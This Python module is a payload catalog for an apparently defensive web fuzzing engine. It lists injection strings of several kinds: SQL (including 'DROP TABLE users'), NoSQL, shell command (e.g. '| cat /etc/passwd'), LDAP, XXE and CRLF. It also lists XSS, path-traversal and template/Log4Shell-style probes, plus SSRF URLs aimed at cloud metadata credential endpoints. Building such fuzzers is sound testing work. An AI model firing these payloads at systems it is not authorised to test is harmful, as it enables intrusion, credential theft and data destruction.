"""Fuzz payload catalog.

Payloads are grouped by category so the catalog is easy to extend: add a new
entry to :data:`PAYLOAD_CATEGORIES` (or append to an existing list) and the
engine will pick it up automatically.

Every payload is a Python value. Most are ``str`` but some are intentionally
non-string (``int``, ``float``, ``list``, ``dict``, ``bool``, ``None``) so that
JSON bodies can exercise type-confusion bugs. The engine is responsible for
coercing values to strings when a given transport (query string, form body,
headers) requires it.
"""

from __future__ import annotations

import random
import string
from typing import Any, Dict, List

# ---------------------------------------------------------------------------
# Boundary values
# ---------------------------------------------------------------------------
BOUNDARY: List[Any] = [
    "",  # empty string
    " ",  # single space
    "A" * 10_000,  # very long string (10k chars)
    "A" * 100_000,  # extremely long string (100k chars)
    "foo\x00bar",  # embedded null byte
    "\x00",  # lone null byte
    "\uffff",  # unicode max BMP code point
    "\U0001f4a9",  # 4-byte unicode (pile of poo emoji)
    "\u200b\u200c\u200d",  # zero-width space / non-joiner / joiner
    "\u202e" + "gnp.txt",  # RTL override (filename spoof)
    "\ufeff",  # zero-width no-break space / BOM
    "café",  # combining / accented characters
    "e\u0301",  # 'e' + combining acute accent (NFD form of é)
    "\t\n\r",  # whitespace control characters
    "\\",  # lone backslash
    "'" * 100,  # many quotes
    "\"" * 100,
]

# ---------------------------------------------------------------------------
# Numeric edge cases
# ---------------------------------------------------------------------------
NUMERIC: List[Any] = [
    0,
    -1,
    1,
    2_147_483_647,  # INT_MAX (signed 32-bit)
    -2_147_483_648,  # INT_MIN (signed 32-bit)
    9_223_372_036_854_775_807,  # INT64_MAX
    -9_223_372_036_854_775_808,  # INT64_MIN
    18_446_744_073_709_551_615,  # UINT64_MAX
    3.14159,
    -0.0,
    1.7976931348623157e308,  # near double max
    5e-324,  # smallest subnormal double
    "NaN",
    "Infinity",
    "-Infinity",
    "1e100",  # scientific notation as string
    "0x1F",  # hex literal
    "0o17",  # octal literal
    "0b1010",  # binary literal
    "   42   ",  # number with surrounding whitespace
    "007",  # leading zeros
]

# ---------------------------------------------------------------------------
# Format strings
# ---------------------------------------------------------------------------
FORMAT_STRINGS: List[Any] = [
    "%s%s%s%s%s",
    "%n%n%n",
    "%x%x%x%x",
    "%d%d%d",
    "{0}{1}{2}",
    "{{7*7}}",  # template injection probe
    "${7*7}",
    "#{7*7}",
    "${jndi:ldap://x}",  # Log4Shell style
    "${env:PATH}",
    "{{config}}",
    "<%= 7*7 %>",
]

# ---------------------------------------------------------------------------
# Injection attempts
# ---------------------------------------------------------------------------
SQL_INJECTION: List[Any] = [
    "' OR '1'='1",
    "' OR '1'='1' --",
    "'; DROP TABLE users; --",
    "1; DROP TABLE users",
    "' UNION SELECT NULL--",
    "admin'--",
    "' OR 1=1#",
    "\" OR \"\"=\"",
    "1' AND SLEEP(5)--",
    ") OR ('1'='1",
]

NOSQL_INJECTION: List[Any] = [
    {"$ne": None},
    {"$gt": ""},
    {"$where": "1==1"},
    {"$regex": ".*"},
    '{"$ne": null}',
    "';return true;var x='",
    "[$ne]=1",
]

COMMAND_INJECTION: List[Any] = [
    "; ls",
    "| cat /etc/passwd",
    "& whoami",
    "&& id",
    "|| id",
    "`id`",
    "$(id)",
    "; sleep 5",
    "\n/bin/ls -al\n",
    "; ping -c 1 127.0.0.1",
]

LDAP_INJECTION: List[Any] = [
    "*",
    "*)(uid=*))(|(uid=*",
    "admin)(&)",
    "*)(objectClass=*",
    ")(cn=*",
]

XML_XXE: List[Any] = [
    '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>',
    '<!ENTITY xxe SYSTEM "http://169.254.169.254/">',
    "<![CDATA[<script>alert(1)</script>]]>",
    "<foo>&xxe;</foo>",
]

SSRF_URLS: List[Any] = [
    "http://169.254.169.254/latest/meta-data/",
    "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
    "http://metadata.google.internal/computeMetadata/v1/",
    "http://127.0.0.1:22",
    "http://localhost:6379",
    "file:///etc/passwd",
    "gopher://127.0.0.1:6379/_INFO",
    "dict://127.0.0.1:11211/",
    "http://[::1]/",
    "http://0.0.0.0:80/",
]

PATH_TRAVERSAL: List[Any] = [
    "../../../etc/passwd",
    "../../../../../../etc/passwd",
    "..\\..\\..\\windows\\win.ini",
    "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",  # URL-encoded traversal
    "..%252f..%252f..%252fetc%252fpasswd",  # double-encoded
    "....//....//....//etc/passwd",  # filter-bypass traversal
    "/etc/passwd",
    "C:\\Windows\\System32\\drivers\\etc\\hosts",
]

# ---------------------------------------------------------------------------
# XSS payloads
# ---------------------------------------------------------------------------
XSS: List[Any] = [
    "<script>alert(1)</script>",
    "\"><img src=x onerror=alert(1)>",
    "<img src=x onerror=1>",
    "'><svg/onload=alert(1)>",
    "javascript:alert(1)",
    "<body onload=alert(1)>",
    "<iframe src=javascript:alert(1)>",
    "\"><input autofocus onfocus=alert(1)>",
    "<a href=\"javascript:alert(1)\">x</a>",
    "<<SCRIPT>alert(1);//<</SCRIPT>",
    "<details open ontoggle=alert(1)>",
]

# ---------------------------------------------------------------------------
# Type confusion (non-string JSON types where a string may be expected)
# ---------------------------------------------------------------------------
TYPE_CONFUSION: List[Any] = [
    ["a", "b", "c"],  # array where string expected
    [],  # empty array
    [1, 2, 3],
    {"nested": {"deep": {"value": 1}}},  # nested object
    {},  # empty object
    True,
    False,
    None,
    [{"k": "v"}, {"k": "v2"}],  # array of objects
    [[1], [2], [3]],  # nested arrays
    0,  # falsy number
    {"__proto__": {"admin": True}},  # prototype pollution probe
]

# ---------------------------------------------------------------------------
# Encoding tricks
# ---------------------------------------------------------------------------
ENCODING: List[Any] = [
    "%3Cscript%3E",  # URL-encoded <script>
    "%253Cscript%253E",  # double URL-encoded
    "&#60;script&#62;",  # HTML entity encoded
    "&lt;script&gt;",
    "\\u003cscript\\u003e",  # unicode-escaped
    "SeLeCt",  # mixed-case keyword (filter bypass)
    "ＳＥＬＥＣＴ",  # fullwidth unicode (normalizes to SELECT)
    "%00",  # encoded null
    "%0d%0a",  # encoded CRLF (header injection)
    "test%0d%0aSet-Cookie:%20x=y",  # CRLF header injection
    "\uff0e\uff0e\uff0f",  # fullwidth ../ (normalization bypass)
]


def random_bytes_payload(min_len: int = 1, max_len: int = 64) -> str:
    """Return a string of random printable + non-printable characters."""
    length = random.randint(min_len, max_len)
    alphabet = string.printable + "".join(chr(c) for c in range(0x80, 0x100))
    return "".join(random.choice(alphabet) for _ in range(length))


def random_json_structure(depth: int = 0, max_depth: int = 3) -> Any:
    """Generate a small random JSON-compatible structure.

    Recurses up to ``max_depth`` levels, mixing scalars, lists and dicts.
    """
    if depth >= max_depth or random.random() < 0.3:
        # terminal scalar
        return random.choice(
            [
                random.randint(-1000, 1000),
                random.random() * 1000,
                random_bytes_payload(1, 16),
                random.choice([True, False, None]),
            ]
        )
    if random.random() < 0.5:
        return [random_json_structure(depth + 1, max_depth) for _ in range(random.randint(0, 4))]
    return {
        random_bytes_payload(1, 8): random_json_structure(depth + 1, max_depth)
        for _ in range(random.randint(0, 4))
    }


# Static categories (the dynamic ones are generated per-request).
PAYLOAD_CATEGORIES: Dict[str, List[Any]] = {
    "boundary": BOUNDARY,
    "numeric": NUMERIC,
    "format_string": FORMAT_STRINGS,
    "sql_injection": SQL_INJECTION,
    "nosql_injection": NOSQL_INJECTION,
    "command_injection": COMMAND_INJECTION,
    "ldap_injection": LDAP_INJECTION,
    "xml_xxe": XML_XXE,
    "ssrf": SSRF_URLS,
    "path_traversal": PATH_TRAVERSAL,
    "xss": XSS,
    "type_confusion": TYPE_CONFUSION,
    "encoding": ENCODING,
}


def iter_catalog_payloads() -> List[tuple[str, Any]]:
    """Return every static ``(category, payload)`` pair in the catalog."""
    pairs: List[tuple[str, Any]] = []
    for category, payloads in PAYLOAD_CATEGORIES.items():
        for payload in payloads:
            pairs.append((category, payload))
    return pairs


def build_payload_pool(iterations: int) -> List[tuple[str, Any]]:
    """Build a list of ``(category, payload)`` pairs of length ``iterations``.

    The static catalog is used first (so every curated payload is always
    exercised at least once). If more payloads are requested than the catalog
    holds, the remainder is filled with randomly generated fuzz data. If fewer
    are requested, a random sample of the catalog is returned.
    """
    catalog = iter_catalog_payloads()
    pool: List[tuple[str, Any]] = []

    if iterations <= len(catalog):
        # Deterministic shuffle keeps variety while honoring the count.
        pool = random.sample(catalog, iterations)
        return pool

    # Use the entire catalog, then top up with random payloads.
    pool.extend(catalog)
    remaining = iterations - len(catalog)
    for _ in range(remaining):
        if random.random() < 0.5:
            pool.append(("random_bytes", random_bytes_payload()))
        else:
            pool.append(("random_json", random_json_structure()))
    return pool
